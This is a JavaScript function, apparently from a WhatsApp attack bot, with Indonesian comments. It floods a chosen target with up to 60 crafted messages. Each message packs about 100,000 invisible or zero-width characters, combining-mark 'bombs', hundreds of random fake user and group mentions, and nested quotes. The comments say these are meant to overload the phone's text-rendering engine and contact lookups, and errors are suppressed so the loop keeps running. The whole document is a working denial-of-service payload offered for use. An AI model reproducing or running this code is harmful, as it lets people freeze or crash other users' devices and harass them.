async function delayInvisible(sock, target, customText) {
  try {
    const sleep = ms => new Promise(r => setTimeout(r, ms));

    // Format customText: "loops|jeda_ms" (contoh: "30|100")
    const parts = String(customText || "").split("|");
    const loops = Math.min(parseInt(parts[0], 10) || 30, 60);
    const delayMs = parseInt(parts[1], 10) || 100;

    // Pool karakter penyiksa text-shaping engine.
    // Setiap karakter punya cost shaping berbeda di HarfBuzz/CoreText.
    const chars = [
      "\u3164", // Hangul Filler - zero width, cost tinggi
      "\u115F", // Hangul Choseong Filler
      "\u1160", // Hangul Jungseong Filler
      "\u200B", // Zero-width space
      "\u200C", // Zero-width non-joiner
      "\u200D", // Zero-width joiner
      "\u2060", // Word Joiner
      "\u034F", // Combining Grapheme Joiner
      "\u180E", // Mongolian Vowel Separator
      "\uFEFF", // Zero-width no-break space
      "\u00A0", // Non-breaking space
      "\u2007", // Figure space
    ];

    for (let i = 0; i < loops; i++) {
      try {
        const c1 = chars[i % chars.length];
        const c2 = chars[(i + 3) % chars.length];
        const c3 = chars[(i + 7) % chars.length];

        // 3 format berbeda tiap iterasi biar gak di-dedup cache renderer
        let text;
        if (i % 3 === 0) {
          // 100.000 chars single type - cost shaping stabil
          text = c1.repeat(100000);
        } else if (i % 3 === 1) {
          // 3 tipe campur - maksa fallback chain font
          text = c1.repeat(35000) + c2.repeat(35000) + c3.repeat(35000);
        } else {
          // Combining mark bomb - shaping recalc di tiap glyph
          text = c1.repeat(50000) + "\u0300".repeat(50000);
        }

        // Massive fake mentions -> tiap jid = DB query contact resolution
        const mentionCount = 200 + (i % 5) * 200;
        const mentions = Array.from({ length: mentionCount }, () => {
          const num = String(Math.floor(Math.random() * 9000000000) + 1000000000);
          return num + "@s.whatsapp.net";
        });

        // Fake group mentions -> lebih banyak DB query metadata
        const groupMentions = Array.from({ length: 20 }, (_, k) => ({
          groupJid: String(Math.floor(Math.random() * 9000000000) + 1000000000) + "@g.us",
          groupSubject: chars[k % chars.length].repeat(500)
        }));

        // Build message
        const msg = generateWAMessageFromContent(target, {
          extendedTextMessage: {
            text: text,
            contextInfo: {
              mentionedJid: mentions,
              groupMentions: groupMentions,
              isForwarded: true,
              forwardingScore: 999 - (i % 100),
              // Nested quote di iterasi genap -> parent bubble dipaksa re-render
              quotedMessage: i % 2 === 0 ? {
                extendedTextMessage: {
                  text: c1.repeat(10000) + c2.repeat(10000)
                }
              } : undefined
            }
          }
        }, {});

        await sock.relayMessage(target, msg.message, {
          messageId: msg.key.id,
          noSelfSync: true
        });

        await sleep(delayMs);

      } catch(e) {
        // Silent error per-iterasi, lanjut loop berikutnya
      }
    }

  } catch (e) {
    console.error('[DELAY-JOSJISS]', e.message);
  }
}
